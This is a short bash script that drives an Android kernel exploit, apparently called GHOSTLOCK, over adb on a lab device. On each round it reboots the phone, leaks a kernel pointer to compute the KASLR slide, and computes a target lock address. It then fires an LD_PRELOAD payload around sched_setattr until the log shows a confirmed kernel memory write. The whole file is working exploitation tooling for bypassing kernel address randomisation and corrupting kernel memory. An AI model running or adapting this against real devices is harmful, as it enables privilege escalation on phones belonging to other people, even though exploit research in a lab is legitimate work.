#!/bin/bash
# Run on lab host. Per boot: (1) lock-presence probe, (2) payload fire.
# Probe: GHOSTLOCK_LOCK=init_task+slide -> if the stamp landed, step [5]
# trylock fails and the walk spins, so the consumer never logs "ret=".
S="${S:?serial}"
ROUNDS=${ROUNDS:-6}
A="timeout 12 adb -s $S"
wait_dev() { for _ in $(seq 1 40); do $A shell true >/dev/null 2>&1 && return 0; sleep 4; done; return 1; }
bid() { $A shell "cat /proc/sys/kernel/random/boot_id" 2>/dev/null | tr -d '\r'; }
lastlog() { $A shell "ls -t /data/local/tmp/log_*.txt 2>/dev/null | head -1" | tr -d '\r'; }

for r in $(seq 1 "$ROUNDS"); do
  $A reboot >/dev/null 2>&1
  wait_dev || { echo "r$r no device"; exit 1; }
  sleep 6
  ip=$($A shell "/data/local/tmp/perf_leak 200" | grep -E '^IP id=21' | head -1 | sed -E 's/.*ip=//' | tr -d '\r')
  [ -n "$ip" ] || { echo "r$r no slide"; continue; }
  sl=$(python3 -c "print('%x' % (0x$ip - 0xffffff800808c148))") 
  L=$(python3 -c "print('%x' % (0xffffff800ac2f980 + 0x$sl))")
  B0=$(bid)

  # 1) presence probe
  $A shell "cd /data/local/tmp && env GHOSTLOCK_SLIDE=$sl GHOSTLOCK_PAYLOAD=1 GHOSTLOCK_LOCK=$L \
      LD_PRELOAD=/data/local/tmp/preload.so timeout -s KILL 8 id </dev/null >/dev/null 2>&1" >/dev/null 2>&1
  sleep 0.3
  P=$(lastlog)
  PT=$($A shell "tail -1 $P" | tr -d '\r')
  case "$PT" in
    *"sched_setattr ret="*) pres="ABSENT";;
    *"sched_setattr pre"*)   pres="PRESENT";;
    *)                       pres="?";;
  esac

  # 2) payload fire
  $A shell "cd /data/local/tmp && env GHOSTLOCK_SLIDE=$sl GHOSTLOCK_PAYLOAD=1 \
      LD_PRELOAD=/data/local/tmp/preload.so timeout -s KILL 8 id </dev/null >/dev/null 2>&1" >/dev/null 2>&1
  sleep 0.3
  P2=$(lastlog)
  PF=$($A shell "grep -E 'post-fire|CONFIRMED' $P2 2>/dev/null | tail -1" | tr -d '\r')
  B1=$(bid)
  echo "r$r slide=$sl stamp=$pres payload='$PF' boot_changed=$([ -n \"$B1\" ] && [ \"$B1\" != \"$B0\" ] && echo YES || echo no)"
  case "$PF" in *CONFIRMED*) echo "*** WRITE CONFIRMED ***"; exit 0;; esac
done
